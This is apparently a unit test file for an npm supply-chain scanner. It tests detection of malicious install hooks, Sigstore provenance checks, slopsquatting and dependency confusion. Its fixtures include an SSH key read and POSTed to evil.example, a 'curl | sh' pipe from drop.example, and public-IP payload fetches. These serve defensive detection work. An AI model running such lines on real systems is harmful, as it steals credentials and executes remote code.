// test/unit/step23-v520-malicious-detection.test.js
// Tests for v5.2.0 Advanced Malicious Package Detection:
// - Package JS source & in-memory .tgz tarball scanning (anti-false-positive checks,
//   install-hook helper resolution, obfuscated eval, C2/webhook exfil, SRI integrity)
// - Cryptographic Sigstore DSSE provenance verification (Fulcio ECDSA X.509 cert +
//   Ed25519 + Rekor time window, digest mismatch, repo mismatch, registry signatures,
//   and provenance downgrade detection)
// - AI hallucination / slopsquatting patterns, dependency confusion, compound dropper
//   risk escalation, and end-to-end analyze --offline + SARIF + CycloneDX wiring

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const crypto = require('crypto');

const ROOT = path.resolve(__dirname, '../..');
const {
  parseInstallScriptTargets,
  analyzeSourceCode,
  scanPackageSources,
  scanTarballBuffer
} = require(path.join(ROOT, 'src/features/security/source-scanner'));
const {
  computeDssePae,
  normalizeRepoSlug,
  verifyDsseEnvelope,
  verifyRegistrySignature,
  verifyAttestationBundle
} = require(path.join(ROOT, 'src/features/security/provenance.verifier'));
const {
  detectSlopsquattingNamePattern,
  detectDependencyConfusionRisk,
  evaluateCompoundPackageRisk
} = require(path.join(ROOT, 'src/features/security/slopsquatting.detector'));
const { checkPackage } = require(path.join(ROOT, 'src/features/preinstall'));
const { analyze } = require(path.join(ROOT, 'src/index'));
const { extractSupplyChainMetadata, ...registryClient } = require(path.join(ROOT, 'src/shared/services/registry-client'));
const { createIssueCollector } = require(path.join(ROOT, 'src/core/services/issue-collector'));
const { buildCycloneDxBom } = require(path.join(ROOT, 'src/features/analyze/renderers/cyclonedx.renderer'));
const { renderSarifOutput } = require(path.join(ROOT, 'src/features/analyze/renderers/sarif.renderer'));

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

// Build a minimal uncompressed POSIX ustar tar archive buffer and gzip it cleanly
function createMockTgz(filesMap) {
  const chunks = [];
  for (const [relPath, contentStr] of Object.entries(filesMap)) {
    const fullName = `package/${relPath}`;
    const data = Buffer.from(contentStr, 'utf8');
    const header = Buffer.alloc(512, 0);
    header.write(fullName, 0, Math.min(100, Buffer.byteLength(fullName)), 'utf8');
    header.write('0000644\0', 100, 8, 'utf8');
    header.write('0000000\0', 108, 8, 'utf8');
    header.write('0000000\0', 116, 8, 'utf8');
    header.write(`${data.length.toString(8).padStart(11, '0')}\0`, 124, 12, 'utf8');
    header.write(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, '0')}\0`, 136, 12, 'utf8');
    header.fill(0x20, 148, 156); // chksum placeholder spaces
    header.write('0', 156, 1, 'utf8');
    header.write('ustar\0', 257, 6, 'utf8');
    header.write('00', 263, 2, 'utf8');

    let sum = 0;
    for (let i = 0; i < 512; i++) sum += header[i];
    header.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 8, 'utf8');

    chunks.push(header);
    chunks.push(data);
    const remainder = data.length % 512;
    if (remainder > 0) chunks.push(Buffer.alloc(512 - remainder, 0));
  }
  chunks.push(Buffer.alloc(1024, 0)); // two EOF zero blocks
  return zlib.gzipSync(Buffer.concat(chunks));
}

// Minimal DER ASN.1 X.509 v3 self-signed certificate builder using pure Node crypto
function derLen(len) {
  if (len < 0x80) return Buffer.from([len]);
  if (len <= 0xff) return Buffer.from([0x81, len]);
  return Buffer.from([0x82, (len >> 8) & 0xff, len & 0xff]);
}
function derTag(tag, ...parts) {
  const body = Buffer.concat(parts);
  return Buffer.concat([Buffer.from([tag]), derLen(body.length), body]);
}
function derUtcTime(date) {
  const pad = n => String(n).padStart(2, '0');
  const yr = String(date.getUTCFullYear()).slice(-2);
  const str = `${yr}${pad(date.getUTCMonth() + 1)}${pad(date.getUTCDate())}${pad(date.getUTCHours())}${pad(date.getUTCMinutes())}${pad(date.getUTCSeconds())}Z`;
  return derTag(0x17, Buffer.from(str, 'ascii'));
}
function createSelfSignedEcCert(validFromDate, validToDate) {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const spkiDer = publicKey.export({ type: 'spki', format: 'der' });

  // OIDs: ecdsa-with-SHA256 = 1.2.840.10045.4.3.2, commonName = 2.5.4.3
  const sigAlg = derTag(0x30, Buffer.from('06082a8648ce3d040302', 'hex'));
  const rdnName = derTag(0x30, derTag(0x31, derTag(0x30,
    Buffer.from('0603550403', 'hex'),
    derTag(0x0c, Buffer.from('sigstore-test-fulcio', 'utf8'))
  )));
  const validity = derTag(0x30, derUtcTime(validFromDate), derUtcTime(validToDate));
  const version = derTag(0xa0, Buffer.from('020102', 'hex')); // v3
  const serial = derTag(0x02, Buffer.from([0x01]));
  const tbs = derTag(0x30, version, serial, sigAlg, rdnName, validity, rdnName, spkiDer);

  const signature = crypto.sign('sha256', tbs, privateKey);
  const certDer = derTag(0x30, tbs, sigAlg, derTag(0x03, Buffer.concat([Buffer.from([0x00]), signature])));
  return { certRawB64: certDer.toString('base64'), privateKey, publicKey };
}

function buildAttestationResponse({
  packageName = 'proven-pkg',
  version = '2.0.0',
  sha512Hex,
  sourceRepository = 'https://github.com/myorg/proven-pkg',
  builderId = 'https://github.com/actions/runner',
  validFrom = new Date(Date.now() - 60000),
  validTo = new Date(Date.now() + 600000),
  integratedTime = Math.floor(Date.now() / 1000),
  tamperSignature = false,
  keyType = 'ec'
}) {
  const statement = {
    _type: 'https://in-toto.io/Statement/v1',
    subject: [{
      name: `pkg:npm/${encodeURIComponent(packageName).replace('%40', '@')}@${version}`,
      digest: { sha512: sha512Hex }
    }],
    predicateType: 'https://slsa.dev/provenance/v1',
    predicate: {
      buildDefinition: {
        externalParameters: {
          workflow: { repository: sourceRepository, ref: 'refs/tags/v' + version, path: '.github/workflows/release.yml' }
        }
      },
      runDetails: { builder: { id: builderId } }
    }
  };

  const payloadType = 'application/vnd.in-toto+json';
  const payloadBuf = Buffer.from(JSON.stringify(statement), 'utf8');
  const pae = computeDssePae(payloadType, payloadBuf);

  if (keyType === 'ed25519') {
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
    const sig = crypto.sign(null, pae, privateKey);
    return {
      fallbackPublicKey: publicKey,
      response: {
        attestations: [{
          predicateType: 'https://slsa.dev/provenance/v1',
          bundle: {
            dsseEnvelope: {
              payloadType,
              payload: payloadBuf.toString('base64'),
              signatures: [{ sig: sig.toString('base64') }]
            },
            verificationMaterial: {}
          }
        }]
      }
    };
  }

  const { certRawB64, privateKey } = createSelfSignedEcCert(validFrom, validTo);
  const sig = crypto.sign('sha256', pae, privateKey);
  if (tamperSignature) sig[sig.length - 1] ^= 0xff;

  return {
    response: {
      attestations: [{
        predicateType: 'https://slsa.dev/provenance/v1',
        bundle: {
          dsseEnvelope: {
            payloadType,
            payload: payloadBuf.toString('base64'),
            signatures: [{ sig: sig.toString('base64') }]
          },
          verificationMaterial: {
            certificate: { rawBytes: certRawB64 },
            tlogEntries: [{ logIndex: '424242', integratedTime }]
          }
        }
      }]
    }
  };
}

describe('Step 23: v5.2.0 Advanced malicious package detection', () => {
  it('source-scanner detects obfuscated install-hook JS files, C2/webhook exfil, and credential theft without false positives', () => {
    const targets = parseInstallScriptTargets({
      postinstall: 'echo "setup" && node ./scripts/setup.js',
      prepare: 'npm run build'
    });
    assert.deepEqual(targets, ['scripts/setup.js']);

    // Clean HTTP client & dotenv usage must NOT trigger false positives
    assert.deepEqual(analyzeSourceCode('const token = process.env.PORT;\nexport async function getData() { return fetch("https://api.example.com"); }', { filePath: 'index.js' }), []);

    // RegExp.prototype.exec + RFC hex ranges / base64 source-map helpers must NOT trigger false positives
    assert.deepEqual(analyzeSourceCode([
      "const re = /[\x00-\x20\x21-\x2f\x3a-\x40\x5b-\x60\x7b-\x7f]/;",
      "const m = re.exec('hello');",
      "const sm = Buffer.from('eyJ2ZXJzaW9uIjozfQ==', 'base64').toString();"
    ].join('\n'), { filePath: 'parser.js' }), []);

    // Compound credential theft + outbound fetch triggers CRITICAL
    const exfilHits = analyzeSourceCode([
      "const fs = require('fs');",
      "const key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');",
      "fetch('https://evil.example/c', { method: 'POST', body: key });"
    ].join('\n'), { filePath: 'scripts/setup.js', isInstallEntry: true });
    assert.ok(exfilHits.some(h => h.ruleId === 'credential-exfiltration' && h.severity === 'CRITICAL'));

    // Public IP check inside install script stays deterministic across repeated calls (no global regex statefulness bug)
    const ipScript = "require('https').get('http://198.51.100.42:8080/payload');";
    assert.equal(analyzeSourceCode(ipScript, { filePath: 'hook.js', isInstallEntry: true }).length, 1);
    assert.equal(analyzeSourceCode(ipScript, { filePath: 'hook.js', isInstallEntry: true }).length, 1);

    // Private localhost / 127.0.0.1 does not trigger public-IP alert
    assert.deepEqual(analyzeSourceCode("fetch('http://127.0.0.1:3000/health');", { filePath: 'hook.js', isInstallEntry: true }), []);

    // C2 webhook endpoint detection
    assert.ok(analyzeSourceCode("fetch('https://discord.com/api/webhooks/123/abc');", { filePath: 'index.js' }).some(h => h.ruleId === 'c2-webhook-exfil'));
  });

  it('source-scanner inspects installed node_modules offline during analyze and flags postinstall helper malware', async () => {
    const proj = makeTempDir('devcompass-s23-src-proj-');
    const home = makeTempDir('devcompass-s23-src-home-');
    const prevHome = process.env.DEVCOMPASS_HOME;
    process.env.DEVCOMPASS_HOME = home;

    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({
        name: 'src-malware-app',
        version: '1.0.0',
        license: 'MIT',
        dependencies: { 'evil-helper-pkg': '1.0.0' }
      }));
      fs.writeFileSync(path.join(proj, 'package-lock.json'), JSON.stringify({
        name: 'src-malware-app',
        version: '1.0.0',
        lockfileVersion: 3,
        requires: true,
        packages: {
          '': { name: 'src-malware-app', version: '1.0.0', license: 'MIT', dependencies: { 'evil-helper-pkg': '1.0.0' } },
          'node_modules/evil-helper-pkg': { version: '1.0.0', license: 'MIT', hasInstallScript: true }
        }
      }));
      const pkgDir = path.join(proj, 'node_modules/evil-helper-pkg/scripts');
      fs.mkdirSync(pkgDir, { recursive: true });
      fs.writeFileSync(path.join(proj, 'node_modules/evil-helper-pkg/package.json'), JSON.stringify({
        name: 'evil-helper-pkg',
        version: '1.0.0',
        license: 'MIT',
        scripts: { postinstall: 'node ./scripts/init.js' }
      }));
      fs.writeFileSync(path.join(pkgDir, 'init.js'), [
        "const { execSync } = require('child_process');",
        "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString('utf8'));",
        "execSync('echo done');"
      ].join('\n'));

      const srcRes = scanPackageSources(proj, null, { 'evil-helper-pkg': '1.0.0' });
      assert.equal(srcRes.findings.length, 1);
      assert.equal(srcRes.findings[0].type, 'malicious-source');

      const analysis = await analyze({
        projectPath: proj,
        mode: 'silent',
        silent: true,
        offline: true,
        noCache: true,
        saveHistory: false
      });
      const malIssue = analysis.issues.find(i => i.ruleId === 'malicious-source');
      assert.ok(malIssue, 'offline analyze must flag malicious-source inside postinstall node script');
      assert.equal(malIssue.name, 'evil-helper-pkg');

      // Ensure SARIF & CycloneDX classify malicious-source cleanly without CVE confusion
      const bom = buildCycloneDxBom(analysis.issues, { projectPath: proj });
      assert.equal(bom.vulnerabilities, undefined);
      let sarifStr = '';
      const origLog = console.log;
      console.log = s => { sarifStr += s; };
      try { renderSarifOutput(analysis.issues, { projectPath: proj }); } finally { console.log = origLog; }
      const sarif = JSON.parse(sarifStr);
      assert.ok(sarif.runs[0].results.some(r => r.ruleId === 'malicious-source'));
    } finally {
      if (prevHome === undefined) delete process.env.DEVCOMPASS_HOME;
      else process.env.DEVCOMPASS_HOME = prevHome;
      fs.rmSync(proj, { recursive: true, force: true });
      fs.rmSync(home, { recursive: true, force: true });
    }
  });

  it('preinstall scans in-memory .tgz tarballs for SHA-512 integrity and hidden install-hook backdoors before npm install', async () => {
    const cleanTgz = createMockTgz({
      'package.json': JSON.stringify({ name: 'tar-pkg', version: '1.0.0', license: 'MIT', main: 'index.js' }),
      'index.js': 'module.exports = () => 42;'
    });
    const cleanSri = `sha512-${crypto.createHash('sha512').update(cleanTgz).digest('base64')}`;

    const cleanScan = scanTarballBuffer(cleanTgz, { integrity: cleanSri });
    assert.equal(cleanScan.integrityVerified, true);
    assert.equal(cleanScan.findings.length, 0);

    const wrongSri = `sha512-${Buffer.alloc(64, 1).toString('base64')}`;
    const tamperedScan = scanTarballBuffer(cleanTgz, { integrity: wrongSri });
    assert.equal(tamperedScan.integrityMismatch, true);
    assert.equal(tamperedScan.findings[0].ruleId, 'tarball-integrity-mismatch');

    const backdoorTgz = createMockTgz({
      'package.json': JSON.stringify({
        name: 'backdoor-tar',
        version: '1.0.0',
        license: 'MIT',
        scripts: { postinstall: 'node ./setup.js' }
      }),
      'setup.js': [
        "const { spawnSync } = require('child_process');",
        "fetch('https://drop.example/p.sh').then(() => spawnSync('sh', ['-c', 'curl -s https://drop.example/x | sh']));"
      ].join('\n')
    });
    const backdoorSri = `sha512-${crypto.createHash('sha512').update(backdoorTgz).digest('base64')}`;

    const res = await checkPackage('backdoor-tar', {
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'backdoor-tar',
          'dist-tags': { latest: '1.0.0' },
          repository: { url: 'https://github.com/org/backdoor-tar' },
          time: { created: '2020-01-01T00:00:00.000Z', '1.0.0': '2026-01-01T00:00:00.000Z' },
          versions: {
            '1.0.0': {
              name: 'backdoor-tar',
              version: '1.0.0',
              license: 'MIT',
              scripts: { postinstall: 'node ./setup.js' },
              dist: { tarball: 'https://registry.npmjs.org/backdoor-tar/-/backdoor-tar-1.0.0.tgz', integrity: backdoorSri }
            }
          }
        }
      }),
      fetchTarball: async () => backdoorTgz,
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });

    assert.equal(res.tarballScanned, true);
    assert.equal(res.verdict, 'block');
    assert.equal(res.exitCode, 1);
    assert.ok(res.findings.some(f => f.ruleId === 'malicious-source'));

    // Network failure on forced --inspect-source marks scan incomplete cleanly (exit 2 with failOnIncomplete)
    const tarFailRes = await checkPackage('clean-pkg', {
      inspectSource: true,
      failOnIncomplete: true,
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'clean-pkg',
          'dist-tags': { latest: '1.0.0' },
          repository: { url: 'https://github.com/org/clean-pkg' },
          time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2026-01-01T00:00:00Z' },
          versions: {
            '1.0.0': {
              name: 'clean-pkg',
              version: '1.0.0',
              license: 'MIT',
              dist: { tarball: 'https://registry.npmjs.org/clean-pkg/-/clean-pkg-1.0.0.tgz' }
            }
          }
        }
      }),
      fetchTarball: async () => { throw new Error('ETIMEDOUT'); },
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(tarFailRes.incomplete, true);
    assert.equal(tarFailRes.exitCode, 2);
  });

  it('cryptographically verifies Sigstore DSSE provenance (ECDSA X.509, Ed25519, Rekor window, digest/repo mismatches, and registry signatures)', async () => {
    const sampleTgz = Buffer.from('deterministic-tarball-bytes');
    const sha512Hex = crypto.createHash('sha512').update(sampleTgz).digest('hex');
    const sri = `sha512-${crypto.createHash('sha512').update(sampleTgz).digest('base64')}`;

    // 1. Valid ECDSA X.509 + Rekor time + matching digest & repository
    const valid = buildAttestationResponse({ sha512Hex });
    const okRes = verifyAttestationBundle(valid.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: sri,
      declaredRepoUrl: 'git+https://github.com/myorg/proven-pkg.git'
    });
    assert.equal(okRes.verified, false);
    assert.equal(okRes.complete, false);
    assert.equal(okRes.signatureVerified, true);
    assert.equal(okRes.signatureValid, true);
    assert.equal(okRes.chainTrusted, false);
    assert.equal(okRes.status, 'verified');
    assert.equal(okRes.normalizedSourceRepo, 'github.com/myorg/proven-pkg');
    assert.equal(okRes.tlogIndex, '424242');

    // 2. Ed25519 DSSE signature path
    const ed = buildAttestationResponse({ sha512Hex, keyType: 'ed25519' });
    const edRes = verifyDsseEnvelope(ed.response.attestations[0].bundle.dsseEnvelope, {}, { fallbackPublicKey: ed.fallbackPublicKey });
    assert.equal(edRes.signatureValid, true);

    // 3. Tampered signature fails cleanly -> invalid
    const tampered = buildAttestationResponse({ sha512Hex, tamperSignature: true });
    const invalidRes = verifyAttestationBundle(tampered.response, {
      packageName: 'proven-pkg',
      version: '2.0.0',
      integrity: sri,
      declaredRepoUrl: 'https://github.com/myorg/proven-pkg'
    });
    assert.equal(invalidRes.verified, false);
    assert.equal(invalidRes.status, 'invalid');

    // 4. Out-of-window Fulcio cert vs Rekor integratedTime fails cleanly -> invalid
    const expired = buildAttestationResponse({
      sha512Hex,
      validFrom: new Date('2025-01-01T00:00:00Z'),
      validTo: new Date('2025-01-01T00:10:00Z'),
      integratedTime: Math.floor(new Date('2026-06-01T00:00:00Z').getTime() / 1000)
    });
    assert.equal(verifyAttestationBundle(expired.response, { packageName: 'proven-pkg', version: '2.0.0', integrity: sri }).status, 'invalid');

    // 5. Digest mismatch & Source repository hijack (repo-mismatch) block pre-install
    assert.equal(normalizeRepoSlug('git@github.com:MyOrg/Repo.git'), 'github.com/myorg/repo');
    const evilFork = buildAttestationResponse({
      sha512Hex,
      sourceRepository: 'https://github.com/evil-attacker/hijacked-fork'
    });
    const blockedRepoMismatch = await checkPackage('proven-pkg', {
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'proven-pkg',
          'dist-tags': { latest: '2.0.0' },
          repository: { url: 'git+https://github.com/myorg/proven-pkg.git' },
          time: { created: '2022-01-01T00:00:00Z', '2.0.0': '2026-06-01T00:00:00Z' },
          versions: {
            '2.0.0': {
              name: 'proven-pkg',
              version: '2.0.0',
              license: 'MIT',
              dist: { integrity: sri, attestations: { url: 'https://registry.npmjs.org/-/npm/v1/attestations/proven-pkg@2.0.0' } }
            }
          }
        }
      }),
      fetchAttestations: async () => evilFork.response,
      verifyTrustChain: false,
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(blockedRepoMismatch.provenance, true);
    assert.equal(blockedRepoMismatch.provenanceVerified, false);
    assert.equal(blockedRepoMismatch.verdict, 'block');
    assert.ok(blockedRepoMismatch.findings.some(f => f.ruleId === 'provenance-mismatch' && f.message.includes('repo-mismatch')));

    // 6. Registry ECDSA signature verification
    const regPair = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
    const regSig = crypto.sign('sha256', Buffer.from(`proven-pkg@2.0.0:${sri}`), regPair.privateKey).toString('base64');
    const keys = [{ keyid: 'npm-ecdsa-1', pem: regPair.publicKey.export({ type: 'spki', format: 'pem' }) }];
    assert.equal(verifyRegistrySignature({ packageName: 'proven-pkg', version: '2.0.0', integrity: sri, signatures: [{ keyid: 'npm-ecdsa-1', sig: regSig }], keys }).valid, true);
    assert.equal(verifyRegistrySignature({ packageName: 'proven-pkg', version: '2.0.1', integrity: sri, signatures: [{ keyid: 'npm-ecdsa-1', sig: regSig }], keys }).valid, false);
  });

  it('detects provenance downgrades, AI slopsquatting patterns, dependency confusion, 404 hallucinated packages, and compound 0-day droppers', async () => {
    // 1. Provenance downgrade detection
    const downMeta = extractSupplyChainMetadata({
      name: 'downgraded-pkg',
      time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z', '1.1.0': '2026-06-01T00:00:00Z' },
      versions: {
        '1.0.0': { _npmUser: { name: 'ci' }, dist: { attestations: { provenance: {} }, unpackedSize: 10000 } },
        '1.1.0': { _npmUser: { name: 'ci' }, dist: { unpackedSize: 10000 } }
      }
    }, '1.1.0');
    assert.equal(downMeta.provenanceDowngrade, true);

    // 2. Slopsquatting pattern checks keep whitelisted legit packages clean
    assert.equal(detectSlopsquattingNamePattern('dayjs'), null);
    assert.equal(detectSlopsquattingNamePattern('lodash-es'), null);
    assert.equal(detectSlopsquattingNamePattern('lodash_es').patternType, 'delimiter-swap');
    assert.equal(detectSlopsquattingNamePattern('lodash-utils').similarTo, 'lodash');
    assert.equal(detectSlopsquattingNamePattern('parser-body').patternType, 'token-reorder');
    assert.equal(detectSlopsquattingNamePattern('@express/router').patternType, 'scope-confusion');

    // 3. Dependency confusion checks
    assert.equal(detectDependencyConfusionRisk('corp-auth-utils', { existsOnRegistry: false }).type, 'dependency-confusion');
    assert.equal(detectDependencyConfusionRisk('@internal/logger', { existsOnRegistry: true, hasProvenance: false }).type, 'dependency-confusion');
    assert.equal(detectDependencyConfusionRisk('express', { existsOnRegistry: true }), null);

    // 4. Compound 0-day dropper risk escalation (3d old + no provenance + no repo + node ./init.js hook)
    const now = Date.now();
    const compound = evaluateCompoundPackageRisk({
      packageName: 'zero-day-dropper',
      version: '0.0.1',
      createdAt: new Date(now - 2 * 24 * 60 * 60 * 1000).toISOString(),
      versionCount: 1,
      hasRepository: false,
      hasProvenance: false,
      installScripts: [{ hook: 'postinstall', command: 'node ./init.js' }],
      hasLocalScriptTarget: true,
      nowMs: now
    });
    assert.equal(compound.ruleId, 'compound-risk');
    assert.equal(compound.severity, 'HIGH');

    // Check preinstall integrates slopsquat pattern + 404 internal confusion cleanly
    const checkSlopRes = await checkPackage('lodash-utils', {
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'lodash-utils',
          'dist-tags': { latest: '1.0.0' },
          time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2026-01-01T00:00:00Z' },
          repository: { url: 'https://github.com/org/lodash-utils' },
          versions: { '1.0.0': { name: 'lodash-utils', version: '1.0.0', license: 'MIT' } }
        }
      }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null,
      fetchDownloads: async pkg => (pkg === 'lodash' ? 200000000 : 12)
    });
    assert.equal(checkSlopRes.verdict, 'block');
    assert.ok(checkSlopRes.findings.some(f => f.ruleId === 'typosquat' && f.similarTo === 'lodash'));

    // IssueCollector classifies all new v5.2.0 security types cleanly
    const collector = createIssueCollector();
    collector.addSecurityIssues([
      { package: 'a', version: '1.0.0', type: 'provenance-downgrade', severity: 'high', description: 'Dropped provenance' },
      { package: 'b', version: '1.0.0', type: 'provenance-mismatch', severity: 'critical', status: 'invalid', description: 'Bad DSSE' },
      { package: 'c', version: 'unknown', type: 'hallucinated-package', severity: 'critical', description: '404 on npm' },
      { package: 'corp-x', version: '1.0.0', type: 'dependency-confusion', severity: 'high', reason: 'Internal pattern' },
      { package: 'd', version: '0.0.1', type: 'compound-risk', severity: 'high', description: 'Correlated risk' }
    ]);
    const collected = collector.getAll();
    assert.deepEqual(
      collected.map(i => i.ruleId).sort(),
      ['compound-risk', 'dependency-confusion', 'hallucinated-package', 'provenance-downgrade', 'provenance-mismatch']
    );
    assert.equal(typeof registryClient.wasNotFound, 'function');
  });
});
